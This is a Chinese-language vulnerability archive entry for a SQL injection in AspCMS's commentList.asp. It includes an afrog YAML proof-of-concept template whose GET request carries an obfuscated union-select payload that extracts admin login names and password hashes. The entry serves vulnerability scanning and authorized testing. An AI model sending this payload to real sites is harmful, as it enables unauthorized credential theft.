---
title: 'aspcms-commentlist-sql-injection: AspCMS commentList.asp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AspCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aspcms-commentlist-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/aKfZfDAmZHX2PRFuYHJMsJKSwh6fscVYvCq_adYG4eYz5xJaskkwM8mRP15P1NlnF5Wvv0ow8TE6mlQj6EA1y3aN7l4H3yO12T-k8QLEd2Qu6FZzxhJleVmsnA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/AspCMS-commentList.asp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20250106/blob/main/AspCMS/AspCMS%E7%B3%BB%E7%BB%9FcommentList.asp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://adg.csdn.net/696f267e437a6b4033697e65.html
- https://www.ddpoc.com/DVB-2021-821.html
- https://www.cnblogs.com/xfjt/p/20008276
- https://github.com/emadshanab/goby-poc5/blob/main/AspCMS_commentList.asp_SQLinjection_vulnerability.json
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/AspCMS/AspCMS%E7%B3%BB%E7%BB%9FcommentList.asp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.chabug.org/web/384.html
- https://cn-sec.com/archives/2301459.html
- https://github.com/emadshanab/Goby_POC10
---

# aspcms-commentlist-sql-injection: AspCMS commentList.asp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aKfZfDAmZHX2PRFuYHJMsJKSwh6fscVYvCq_adYG4eYz5xJaskkwM8mRP15P1NlnF5Wvv0ow8TE6mlQj6EA1y3aN7l4H3yO12T-k8QLEd2Qu6FZzxhJleVmsnA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AspCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AspCMS commentList.asp 存在SQL注入漏洞，攻击者通过漏洞可以获取管理员md5的密码 app="ASPCMS"

## PoC

```yaml
id: aspcms-commentlist-sql-injection

info:
  name: AspCMS commentList.asp SQL注入漏洞
  author: daffainfo
  severity: high
  verified: false
  description: |-
    AspCMS commentList.asp 存在SQL注入漏洞，攻击者通过漏洞可以获取管理员md5的密码 app="ASPCMS"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/AspCMS%20commentList.asp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: aspcms,sqlinjection
  created: 2023/12/29

rules:
  r0:
    request:
      method: GET
      path: /plug/comment/commentList.asp?id=-1%20unmasterion%20semasterlect%20top%201%20UserID,GroupID,LoginName,Password,now(),null,1%20%20frmasterom%20{prefix}user
    expression: response.status == 200 && response.body.bcontains(b'<div class=line1>') && response.body.bcontains(b'<div class=line2>')
expression: r0()
```

独立文件：[`pocs/2025/2025_aspcms-commentlist-sql-injection-aspcms-commentlist-asp-sql注入漏洞.yaml`](../../pocs/2025/2025_aspcms-commentlist-sql-injection-aspcms-commentlist-asp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aspcms-commentlist-sql-injection.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/AspCMS-commentList.asp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/Sec-Fork/POC-20250106/blob/main/AspCMS/AspCMS%E7%B3%BB%E7%BB%9FcommentList.asp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://adg.csdn.net/696f267e437a6b4033697e65.html
- https://www.ddpoc.com/DVB-2021-821.html
- https://www.cnblogs.com/xfjt/p/20008276
- https://github.com/emadshanab/goby-poc5/blob/main/AspCMS_commentList.asp_SQLinjection_vulnerability.json
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/AspCMS/AspCMS%E7%B3%BB%E7%BB%9FcommentList.asp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.chabug.org/web/384.html
- https://cn-sec.com/archives/2301459.html
- https://github.com/emadshanab/Goby_POC10
